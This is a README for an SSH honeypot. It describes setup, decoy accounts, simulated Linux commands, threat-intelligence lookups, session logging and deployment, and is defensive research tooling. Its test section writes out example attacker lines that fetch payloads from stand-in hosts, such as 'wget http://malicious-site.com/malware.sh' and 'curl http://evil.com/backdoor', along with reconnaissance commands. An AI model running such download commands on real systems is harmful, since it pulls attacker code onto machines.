# 🍯 SSH Honeypot

A sophisticated SSH honeypot that captures and analyzes malicious SSH login attempts with real-time threat intelligence.

## 🎯 What is This?

An SSH honeypot that mimics a vulnerable Linux server to attract attackers. It logs all activity, provides threat intelligence via VirusTotal, and tracks attacker geolocation.

## ✨ Features

- **Real SSH Server**: Full SSH protocol implementation on port 2222
- **Threat Intelligence**: Automatic VirusTotal IP reputation checking
- **Geolocation**: Track where attacks originate from
- **Interactive Shell**: 50+ realistic Linux commands
- **Fake File System**: Convincing directory structure with fake sensitive files
- **Comprehensive Logging**: Session recordings and command history
- **Multi-User Support**: Multiple valid login accounts

## 🚀 Quick Start

### Prerequisites
- Python 3.7+
- Internet connection (for threat intelligence)

### Installation

```bash
# Install dependencies
pip install -r requirements.txt

# Configure API keys
# Copy the example environment file
cp .env.example .env

# Edit .env and add your VirusTotal API key
# Get free key from: https://www.virustotal.com/gui/join-us
# VIRUSTOTAL_API_KEY=your_actual_key_here

# Start the honeypot
python honeypot.py
```

### First Test

```bash
# In another terminal, connect to the honeypot
ssh -p 2222 admin@localhost
# Password: admin123

# Try some commands
whoami
ls
cat mail.txt
ps aux
exit
```

## 🔐 Valid Login Credentials

| Username | Password | Purpose |
|----------|----------|---------|
| `admin` | `admin123` | Main administrator |
| `user1` | `password1` | Regular user |
| `test` | `testpass` | Testing account |

## 🧪 Testing the Honeypot

### Local Testing

**1. Start the honeypot:**
```bash
python honeypot.py
```

You should see:
```
[+] Generating new host key: server_rsa.key
[+] SSH Honeypot listening on 0.0.0.0:2222
```

**2. Connect from another terminal:**
```bash
ssh -p 2222 admin@localhost
```

**3. Try these commands:**
```bash
# Basic commands
whoami              # Shows: admin
pwd                 # Shows: /home
ls                  # Lists fake directories

# Navigate filesystem
cd Documents
ls
cat mail.txt        # Shows fake email with credentials

# System info
uname -a            # Fake Linux system info
ps aux              # Fake running processes
ifconfig            # Fake network interfaces

# Security commands
sudo -l             # Shows fake sudo permissions
history             # Shows command history
env                 # Shows environment variables

# Exit
exit
```

### Remote Testing

**From another machine on your network:**
```bash
# Replace with your machine's IP
ssh -p 2222 admin@192.168.1.100
```

### Testing Invalid Credentials

```bash
# Try wrong password
ssh -p 2222 admin@localhost
# Enter: wrongpassword
# Should see: Permission denied

# Try wrong username
ssh -p 2222 hacker@localhost
# Should fail authentication
```

### Testing Attack Scenarios

**1. Credential Harvesting:**
```bash
# Connect and try su command
ssh -p 2222 admin@localhost
su root
# Enter any password - it will be logged
```

**2. Download Attempts:**
```bash
wget http://malicious-site.com/malware.sh
curl http://evil.com/backdoor
# URLs are logged but not actually downloaded
```

**3. Reconnaissance:**
```bash
netstat -an         # Shows fake network connections
ps aux              # Shows fake processes
cat /etc/passwd     # Not implemented (returns error)
```

## 📊 Monitoring Activity

### Real-time Console Output

When someone connects, you'll see:
```
[+] Connection from 192.168.1.50:54321
[!] Attacker Location: New York, NY, US | ISP: Evil Corp
[!] Threat Intelligence: [HIGH THREAT] | Malicious: 5, Suspicious: 2
[AUTH] Login attempt with username: admin and password: admin123
[COMMAND] 192.168.1.50 ran: whoami
[COMMAND] 192.168.1.50 ran: ls
[-] Connection from 192.168.1.50:54321 closed.
```

### Log Files

**Main log (`honeypot.log`):**
```
2024-01-15 14:30:15 - SSH Honeypot started on 0.0.0.0:2222
2024-01-15 14:30:45 - Connection from 192.168.1.50:54321
2024-01-15 14:30:46 - Login attempt with username: admin and password: admin123
2024-01-15 14:30:50 - [COMMAND] 192.168.1.50 ran: whoami
```

**Session logs (`session_IP_timestamp.log`):**
```
Session started: 2024-01-15 14:30:46
Client: 192.168.1.50
Geolocation: New York, NY, US | ISP: Evil Corp

14:30:50 > whoami
    Output: admin
14:30:55 > ls
    Output: Documents  Downloads  Music
```

### Analyzing Logs

```bash
# View real-time activity
tail -f honeypot.log

# Count connections
grep "Connection from" honeypot.log | wc -l

# Most common commands
grep "\[COMMAND\]" honeypot.log | awk '{print $NF}' | sort | uniq -c | sort -nr

# Failed login attempts
grep "Login attempt" honeypot.log | grep -v "admin123\|password1\|testpass"

# Threat detections
grep "THREAT_DETECTED" honeypot.log
```

## ⚙️ Configuration

### Environment Variables (.env file)

Create a `.env` file or copy from `.env.example`:

```bash
cp .env.example .env
```

Edit `.env`:

```bash
# VirusTotal API Configuration
VIRUSTOTAL_API_KEY=your_actual_api_key_here
VIRUSTOTAL_ENABLED=True

# Network settings
HOST=0.0.0.0
PORT=2222

# Log files
LOGFILE=honeypot.log
HOST_KEY_FILE=server_rsa.key
```

**📖 For detailed configuration guide, see [ENV_SETUP.md](ENV_SETUP.md)**

### User Accounts

Edit `honeypot.py` to add/modify users:

```python
self.valid_users = {
    "admin": "admin123",
    "user1": "password1",
    "test": "testpass",
    # Add more users here
}
```

## 🌐 Deployment Options

### Local (Testing)
```bash
python honeypot.py
```

### VPS (Production)
```bash
# On DigitalOcean, AWS, etc.
sudo apt update
sudo apt install python3 python3-pip
pip3 install paramiko requests
python3 honeypot.py

# Run in background
nohup python3 honeypot.py > /dev/null 2>&1 &
```

### Docker
```dockerfile
FROM python:3.9-slim
RUN pip install paramiko requests
COPY honeypot.py .
EXPOSE 2222
CMD ["python", "honeypot.py"]
```

```bash
docker build -t ssh-honeypot .
docker run -d -p 2222:2222 ssh-honeypot
```

## 🛠️ Supported Commands

**File System:** `ls`, `pwd`, `cd`, `mkdir`, `rmdir`, `rm`, `cat`  
**System Info:** `whoami`, `id`, `uname`, `uptime`, `ps`, `free`, `df`, `lscpu`  
**Network:** `ifconfig`, `ip addr`, `netstat`  
**Security:** `sudo`, `su`, `history`, `env`, `crontab`  
**Other:** `wget`, `curl`, `help`, `exit`

## 🔧 Troubleshooting

### Port Already in Use
```bash
# Check what's using port 2222
netstat -tulpn | grep 2222  # Linux
netstat -ano | findstr 2222  # Windows

# Kill the process or change PORT in honeypot.py
```

### Permission Denied
```bash
# Use port > 1024 (default 2222 should work)
# Or run with elevated privileges
sudo python3 honeypot.py  # Linux/macOS
# Run as Administrator on Windows
```

### Cannot Connect
```bash
# Check firewall
sudo ufw allow 2222  # Linux
# Windows: Add firewall rule for port 2222

# Verify honeypot is running
ps aux | grep honeypot
```

### VirusTotal Not Working
```python
# Disable temporarily
VIRUSTOTAL_ENABLED = False

# Or get free API key from:
# https://www.virustotal.com/gui/join-us
```

## 📈 What Gets Logged?

- ✅ IP addresses and connection times
- ✅ Geolocation (city, country, ISP)
- ✅ VirusTotal threat intelligence
- ✅ All login attempts (username + password)
- ✅ Every command executed
- ✅ Failed privilege escalation attempts
- ✅ Download/upload attempts
- ✅ Complete session recordings

## ⚠️ Important Notes

**Security:**
- Don't run on port 22 (real SSH port)
- Don't expose real services on the same machine
- Monitor logs regularly for threats
- Consider legal implications in your jurisdiction

**Performance:**
- Free VirusTotal API: 1000 requests/day
- Logs can grow large - implement rotation
- Each connection spawns a thread

**Not Suitable for Vercel:**
- Requires persistent server process
- Needs custom TCP port binding
- Long-running connections
- Use VPS instead (DigitalOcean, AWS, etc.)

## 📚 Learn More

**Understanding the Fake Environment:**
- Fake files contain "sensitive" data to keep attackers engaged
- Commands return realistic but harmless output
- File system is entirely simulated in memory
- No real system access is provided

**Attack Patterns to Watch:**
- Automated scanners (rapid commands)
- Manual reconnaissance (slow, methodical)
- Credential stuffing (many login attempts)
- Privilege escalation attempts (su, sudo)
- Download attempts (wget, curl)

## 🤝 Contributing

Feel free to:
- Add more commands
- Improve fake file contents
- Enhance threat detection
- Add new features

## 📄 License

MIT License - Use freely for research and education

---

**Made for cybersecurity research and education. Use responsibly.**
